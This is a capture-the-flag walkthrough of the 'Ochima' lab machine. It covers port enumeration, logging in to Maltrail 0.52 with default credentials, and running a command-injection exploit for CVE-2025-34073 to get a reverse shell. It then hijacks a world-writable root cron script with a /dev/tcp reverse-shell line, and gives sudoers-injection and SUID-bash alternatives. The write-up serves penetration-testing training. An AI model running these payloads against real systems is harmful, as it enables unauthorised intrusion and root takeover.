# Ochima

## Initial access

Ran `autorecon` to enumerate the target:

```
sudo autorecon 192.168.236.32
```

Open ports discovered:

- **22** — SSH (OpenSSH 8.9p1 Ubuntu 3ubuntu0.4 (Ubuntu Linux; protocol 2.0))
- **80** — HTTP (Apache httpd 2.4.52 ((Ubuntu)))
- **8338** — HTTP

Browsed to `http://192.168.236.32` — Apache2 default page.

Browsed to `http://192.168.236.32:8338` — identified as **Maltrail version 0.52**, a malicious traffic detection system. Logged in with the default credentials `admin:changeme!`.

Searched online for Maltrail version 0.52 vulnerabilities — found that it is affected by **CVE-2025-34073**, an unauthenticated command injection vulnerability. A proof-of-concept exploit was located at [infcodev/pentesting_scripts](https://github.com/infcodev/pentesting_scripts).

Ran the unauthenticated command injection script and caught a reverse shell using `penelope`:

```
python3 CVE-2025-34073.py -t http://192.168.236.32:8338 -l 192.168.45.208 -p 8338
[+] Target: http://192.168.236.32:8338/login
[+] LHOST: 192.168.45.208
[+] LPORT: 8338
[+] Sending malicious payload...
[+] Check your listener!

# penelope
snort@ochima:/opt/maltrail-0.53$ whoami
snort
```

Retrieved the `local.txt` flag:

```
snort@ochima:/opt/maltrail-0.53$ cd ~
snort@ochima:~$ cat local.txt 
3403e329658ec4493e57182002f3c1e3
```

## Privilege escalation

Uploaded `linpeas.sh` to the target for privilege escalation enumeration. Set up a Python HTTP server on the attacker machine:

```
# Host
python3 -m http.server 80

ip a
inet 192.168.45.208/24

# Target
snort@ochima:~$ cd /tmp
snort@ochima:/tmp$ which wget
/usr/bin/wget
```

Downloaded and ran `linpeas.sh`:

```
snort@ochima:/tmp$ chmod +x linpeas.sh 
snort@ochima:/tmp$ ./linpeas.sh
```

Important findings from the output:

- `/home/snort/etc_backup.tar` — a file potentially containing private SSH keys, found by linpeas.
- Several SGID binaries under `/snap/core20/` owned by `root:shadow`, `root:tty`, `root:systemd-timesync`, `root:systemd-timesync`, and `root:utmp`. Notably, `/usr/bin/write.ul` is an SGID binary owned by `root:tty`.

Searched online for the `/usr/bin/write.ul` SGID binary — it is the `write` utility from `util-linux` (often installed with `-rwxr-sr-x` owned by `root:tty`) and is not a privilege escalation vector. It sends messages from one terminal to another logged-in user's terminal (`write.ul <user> [<ttyname>]`). In CTF boxes it is typically a red herring rather than an escalation path.

Examined `/home/snort/etc_backup.tar` permissions:

```
snort@ochima:/tmp$ ls -al ~/etc_backup.tar 
-rw-r--r-- 1 root root 3829760 Dec  2 12:49 /home/snort/etc_backup.tar
```

- Owned by `root`. This is likely the result of a cron job running as `root` that backs up the `/etc` folder.

Ran `pspy64` to monitor for scheduled processes. Downloaded it from the attacker HTTP server and executed:

```
snort@ochima:/tmp$ wget http://192.168.45.208:80/linux/enum/pspy64

snort@ochima:/tmp$ chmod +x pspy64 
snort@ochima:/tmp$ ./pspy64 
...
2026/12/02 12:51:01 CMD: UID=0     PID=105106 | /bin/bash /var/backups/etc_Backup.sh 
2026/12/02 12:51:01 CMD: UID=0     PID=105105 | /bin/sh -c /var/backups/etc_Backup.sh 
2026/12/02 12:51:01 CMD: UID=0     PID=105107 | tar -cf /home/snort/etc_backup.tar /etc 
```

- `/bin/bash /var/backups/etc_Backup.sh` is executed by `root` every minute.

Checked the script permissions:

```
snort@ochima:/tmp$ ls -al /var/backups/etc_Backup.sh
-rwxrwxrwx 1 root root 54 Dec 11  2023 /var/backups/etc_Backup.sh
```

- The file is **world-writable** (`-rwxrwxrwx`), owned by `root`.

Modified `/var/backups/etc_Backup.sh` to include a reverse shell payload:

```
snort@ochima:/tmp$ nano /var/backups/etc_Backup.sh
#! /bin/bash 
bash -i >& /dev/tcp/192.168.45.208/8338 0>&1
```

Caught a privileged reverse shell with `penelope`:

```
root@ochima:~# whoami
root
```

Retrieved the `proof.txt` flag:

```
root@ochima:~# cd /root
root@ochima:~# cat proof.txt 
a2bd753d2da58c8c7620ba567f6ecd37
```

### Alternative Privilege Escalation — sudoers injection via cron script

The same world-writable `/var/backups/etc_Backup.sh` script can be used to escalate privileges by injecting a sudoers rule instead of a reverse shell. Append the following line to the script:

```
echo 'snort ALL=(ALL) NOPASSWD: ALL' >> /etc/sudoers
```

When the cron job runs as `root`, it writes the `snort` user to `/etc/sudoers` with passwordless sudo access. Afterward, run `sudo su -` to switch to root.

Credit: [Adam Forsythe Bartlett — Ochima Walkthrough](https://medium.com/@adamforsythebartlett/ochima-walkthrough-proving-grounds-practice-75b1d8663322)

### Alternative Privilege Escalation — SUID bash via cron script

The same world-writable `/var/backups/etc_Backup.sh` script can be used to set the SUID bit on `/bin/bash`. Append the following line to the script:

```
chmod u+s /bin/bash
```

When the cron job runs as `root`, it sets the SUID bit on `/bin/bash`. Afterward, run `/bin/bash -p` to obtain a root shell.

Credit: [System Weakness — PG Ochima](https://systemweakness.com/pg-ochima-oscp-prep-ef58187e4cd4)
